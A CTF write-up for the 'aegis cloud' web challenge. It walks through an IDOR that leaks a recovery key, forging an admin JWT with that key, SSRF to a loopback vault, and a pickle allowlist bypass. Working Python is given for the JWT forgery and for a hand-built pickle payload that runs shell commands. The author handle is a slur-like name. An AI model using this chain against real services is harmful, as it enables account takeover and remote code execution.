# aegis cloud — web

Author / Team: niggæ  
Category: web  
Difficulty: [not shown]  
Points: 300  

---

## 1. Challenge Overview

`/api/v1/docs` was where the solve started. the public api snapshot spelled out the jwt flow, an internal account lookup, and an admin url-preview endpoint. not a vulnerability on its own, but a route map instead of blind guessing.

aegis cloud itself was a graybox web challenge from Raijin CTF 2026: one starter account on a fake enterprise cloud app, a single instance, and a flag to pull out of the service.

## 2. Initial Analysis

i logged in with the starter account and traded the web session for an api token.

```text
POST /login -> 302 /dashboard
GET /api/v1/auth/token ->
{"expires_in":43200,"token":"<jwt>"}
```

the jwt decoded to `alg=HS256`, `sub=1`, `role=user`, and `email=jordan.lee@northwind.io`. no admin shortcut hiding in the token itself.

hs256 is symmetric, so whatever verifies a token can also create one. if the signing key was recoverable, the `role` claim was mine to pick.

the `/api/v1/docs` page turned out to be rendered for a guest. it still listed endpoints outside my role, and the interesting one was an internal account lookup:

```text
GET /api/v1/users/<id>
Look up a user account by numeric ID. Intended for internal support tooling;
returns the full account record including contact details and recovery key.
Note: this endpoint was supposed to be restricted to platform admins. A
regression in v1.4.2 loosened the check.
```

the same page described `/api/v1/admin/url-preview`, which fetched a url server side. that was my ssrf candidate.

## 3. Methodology

the regression note made the account lookup my first target. i walked ids 1 through 25 with the user jwt and found that 1 through 9 existed.

```bash
curl -s "$BASE/api/v1/users/3" -H "Authorization: Bearer $USER_JWT"
```

```json
{"id":3,"full_name":"Derek Park","email":"derek.park@aegis-security.io",
 "role":"admin","recovery_key":"<redacted>",...}
```

an idor, then. a normal user could read derek park's full account record, recovery key included. the endpoint checked that i was logged in, not that i owned the id. at that point it was just a data leak, and the metrics note later explained why it was also enough to sign a token.

i also swept a wordlist of api paths with the same user jwt. `/api/v1/admin/config` answered a normal user and handed over a `metrics_token` and a `vault_admin_token`:

```text
api/v1/admin/config | 200 | application/json |
{"flag":"flag{...}","jwt_algorithm":"HS256","metrics_token":"<redacted>","vault_admin_token":"<redacted>"}
```

the sweep also threw flag-shaped bait at me from `/api/v1/admin/flag`, `/api/v1/admin/secrets`, `/api/v1/admin/metrics`, and `/api/v1/admin/jobs/run`. the jobs response hinted that the real runner had moved to an internal vault at `/jobs/run`, and `/api/v1/admin/secrets` repeated the recovery key i already had from the idor, so that was a shortcut i did not need.

the `200` on `/api/v1/admin/config` was a function-level authorization bug: the handler accepted the user jwt without checking the `role` claim.

next i took the metrics token from `/api/v1/admin/config` to `/api/v1/internal/metrics`.

```bash
curl -s "$BASE/api/v1/internal/metrics" -H "X-Metrics-Token: $METRICS_TOKEN"
```

then one line in the response pulled the whole chain together:

```json
"monitoring_notes": [
  "JWT auth active; signing key is derived per-account from each account's recovery_key (admin accounts included).",
  "Admin API surface is documented in the dev snapshot at /api/v1/docs (not intended for production exposure).",
  "Vault microservice healthy on loopback; release artifacts staged for internal retrieval."
]
```

for an hs256 jwt the server computes `HMAC-SHA256(key, base64url(header) + "." + base64url(payload))` and compares the result against the token's third part. if the per-account key is the recovery key, a token for `sub=3` signed with that key verifies as derek. the idor was not just a data leak, it was a signing-key leak.

## 4. Exploitation / Solution

### forge the admin jwt

with derek's recovery key in hand, i forged an hs256 jwt for `sub=3` with `role=admin`.

```python
import base64, hashlib, hmac, json, time

def b64url(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

header = b64url(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
payload = b64url(json.dumps({
    "iss": "aegis-cloud",
    "sub": 3,
    "email": "derek.park@aegis-security.io",
    "role": "admin",
    "iat": int(time.time()),
    "exp": int(time.time()) + 43200,
}, separators=(",", ":")).encode())
message = f"{header}.{payload}".encode()
sig = b64url(hmac.new(recovery_key, message, hashlib.sha256).digest())
admin_jwt = f"{header}.{payload}.{sig}"
```

the token is just `base64url(header).base64url(payload).base64url(signature)`, with no padding on the parts. the `iat` and `exp` claims are unix seconds; i set `exp` 43200 seconds ahead, matching the 12-hour lifetime in the docs. hs256 does not encrypt anything, so i only needed the key and the role claim.

the `recovery_key` value from `/api/v1/users/3` went in as bytes. the saved admin token decoded to the same `sub=3`, `role=admin` claims, and its signature checked out against that key, so the forge was not a guess.

with the user jwt, `GET /api/v1/admin/audit` had returned 403. the forged token got the log. two entries mattered:

```json
{"action":"vault.config","actor_id":3,
 "detail":"Reloaded vault config. Internal admin token: <redacted> (unchanged). Vault root endpoint echoes job signing key for operators."}
{"action":"vault.jobkey","actor_id":3,
 "detail":"Rotated job manifest signing key for /jobs/run. New key: <redacted>. Manifests are HMAC-SHA256(base64(pickle)) and must use pickle protocol >=2; the restricted unpickler enforces a class allowlist."}
```

### ssrf to the loopback vault

the admin url-preview endpoint fetched any url i handed it. the docs listed it as `POST`, but the handler took `GET` in my tests. a loopback scan through the preview found the vault on `127.0.0.1:9998` and the web app itself on `127.0.0.1:9999`.

the fetcher runs inside the app container, so `127.0.0.1` is the container's loopback, not my machine. the inner url also has to be percent-encoded into the `url` query parameter, which `urlencode` handles for me.

without a token, the vault root answered:

```json
{"error":"forbidden","hint":"vault requires X-Vault-Token"}
```

the token from the audit log still worked as a `?token=` query parameter. with it, the root documented the job runner and echoed the signing key:

```json
{"service":"aegis-vault","version":"1.4.2","region":"loopback",
 "job_signing":{"algorithm":"HMAC-SHA256","encoding":"base64(payload).hex_hmac",
 "key":"<redacted>","max_bytes":4096,
 "note":"Manifests are pickle protocol >=2; restricted unpickler enforces a class allowlist."},
 "endpoints":{"jobs_run":{"path":"/jobs/run","params":"manifest=<base64 pickle>, sig=<hmac-sha256-hex>","method":"GET|POST"}},
 "breadcrumb":"Next: POST a signed pickle manifest to /jobs/run. The flag lives only at /etc/aegis/flag and is read by code you control."}
```

the root wanted `X-Vault-Token`, but the same value in the `token` query parameter was accepted too, so the ssrf only needed one url.

### get past the pickle allowlist

the runner unpickled a signed manifest. my obvious gadget was a reduce that called `eval`:

```python
class R:
    def __init__(self, code):
        self.code = code
    def __reduce__(self):
        return (eval, (self.code,))
```

pickle protocol 2 got it rejected:

```json
{"detail":"forbidden class: __builtin__.eval","error":"deserialization rejected"}
```

`posix.system` and `commands.check_output` were rejected too. the function was not the problem, the module name was. python 3's protocol 2 writer still emits the python 2 alias `__builtin__` for builtins because `pickle.dumps` defaults to `fix_imports=True`, and the allowlist took the literal `builtins` path while rejecting `__builtin__`.

so instead of guessing, i scanned candidate classes by building the global opcode directly and signing it:

```python
raw = b"\x80\x02c" + module.encode() + b"\n" + name.encode() + b"\n."
```

`\x80\x02` is the protocol 2 header, `c` is GLOBAL, the module and name are newline-terminated, and `.` stops. the unpickler resolves that pair, and the allowlist decision depended on the literal module path, so the scan told me which paths passed.

`builtins.eval` slipped through:

```text
builtins.eval | 200 | {"kind":"raw","ok":true,"value":"<built-in function eval>"}
builtins.getattr | 200 | {"kind":"raw","ok":true,"value":"<built-in function getattr>"}
```

`builtins.getattr` was allowed too, which might have built a longer chain to `os.system`, but i left that path alone.

### sign the right bytes

my first signed manifest fed the base64 text into the hmac:

```python
b64 = base64.b64encode(raw).decode()
sig = hmac.new(job_key, b64.encode(), hashlib.sha256).hexdigest()
```

hmac only sees bytes, so `base64(raw)` and `raw` are different messages even though they decode to the same pickle. the base64 string is only the transport form. the vault answered `403 {"error":"invalid manifest signature"}` for every payload, even the harmless dict. that was the useful part: the payload was fine, the hmac input was wrong.

the audit log said `HMAC-SHA256(base64(pickle))`, and i read it as "sign the base64 text". the check was over the raw pickle bytes:

```python
b64 = base64.b64encode(raw).decode()
sig = hmac.new(job_key, raw, hashlib.sha256).hexdigest()
```

the vault base64-decodes `manifest`, recomputes the hmac over those bytes, and compares the hex string to `sig`. the digest is 32 bytes, so `hexdigest()` is the right output form. with that change the dict job returned `200 {"kind":"raw","ok":true,"value":"{'job': 'ping', 'cmd': 'id'}"}`, which confirmed the signature path before i fired the real payload.

### read the flag

the working manifest used the same `builtins.eval` gadget. this time i built the protocol 2 bytes by hand so the module name stayed `builtins`:

```python
import base64, hashlib, hmac, json, urllib.parse, urllib.request

code = "__import__('os').popen('cat /etc/aegis/flag').read()"
raw = (b"\x80\x02cbuiltins\neval\nq\x00X"
       + len(code).to_bytes(4, "little")
       + code.encode()
       + b"q\x01\x85q\x02Rq\x03.")
manifest = base64.b64encode(raw).decode()
sig = hmac.new(job_key, raw, hashlib.sha256).hexdigest()

inner = "http://127.0.0.1:9998/jobs/run?" + urllib.parse.urlencode(
    {"manifest": manifest, "sig": sig})
outer = BASE + "/api/v1/admin/url-preview?" + urllib.parse.urlencode({"url": inner})
req = urllib.request.Request(outer, headers={"Authorization": "Bearer " + admin_jwt})
response = json.loads(urllib.request.urlopen(req).read().decode())
print(response["body"])
```

here `job_key` is the byte value echoed by the vault root, `admin_jwt` comes from the forging step, and `BASE` is the instance url. the preview endpoint wrapped the vault response, so only the inner body mattered.

the `c` opcode is GLOBAL, so the bytes spell out `builtins.eval`. `q\x00` memoizes the function, `X` carries a 4-byte little-endian string length and the code, `q\x01` memoizes the string, `\x85` (TUPLE1) builds `(code,)`, and `R` (REDUCE) calls `eval` with that tuple. finally, `q\x03.` memoizes the result and stops. the vault returned:

```json
{"kind":"raw","ok":true,
 "value":"'RAIJIN{8d50566b-f11b-40e1-8c15-fbd4dcb65e66}\\n'"}
```

the trailing newline came from `cat`. i submitted the flag without it:

```text
POST /api/v1/flags/validate
{"stage":1,"flag":"RAIJIN{8d50566b-f11b-40e1-8c15-fbd4dcb65e66}"}
{"ok":true}
```

![pickle eval reads the flag and the validator accepts it](images/07-flag.png)

decoy flags were everywhere. the exposed `.env.exposed`, `config.py.exposed`, and `app.py.exposed` files all held `flag{...}` values, and the admin bait routes returned more of the same. the audit log already had a trail of `flag.submit` records with `"detail":"no"`, which fit the decoy values i had tried. the vault breadcrumb was the correction that mattered: the real flag lives only at `/etc/aegis/flag`, which is exactly what the pickle read.

## 5. Flag

the pickle read `/etc/aegis/flag`, and the validator returned `{"ok":true}` once i dropped the trailing newline. that response is the only scoreboard evidence i have. the exact flag was:

```text
RAIJIN{8d50566b-f11b-40e1-8c15-fbd4dcb65e66}
```

## 6. Lessons Learned

the signature bug cost me the most time. the audit log described the manifest as `HMAC-SHA256(base64(pickle))`, and i signed the base64 text. the vault actually verified the hmac over the raw pickle bytes. next time i would separate the encoding from the mac input and test both before touching the payload.

the allowlist bypass was a good reminder that the string in a pickle is not always the module you mean. python 3 protocol 2 still writes `__builtin__` for builtins, so a filter that only knows the python 3 name can reject the python 2 alias while accepting the real name. i would enumerate the exact global opcodes sooner. `builtins.getattr` was also allowed in the scan, but i never tested a getattr-based chain, so that alternative stays untested.

the decoys were a useful warning. lots of routes and exposed files returned `flag{...}` strings, and the audit log recorded those submissions as `"detail":"no"`. the real target was named in the vault breadcrumb, so i should have trusted the service-specific clue over the flag-shaped bait.

## 7. References

- [python pickle documentation](https://docs.python.org/3/library/pickle.html)
- [python hmac documentation](https://docs.python.org/3/library/hmac.html)
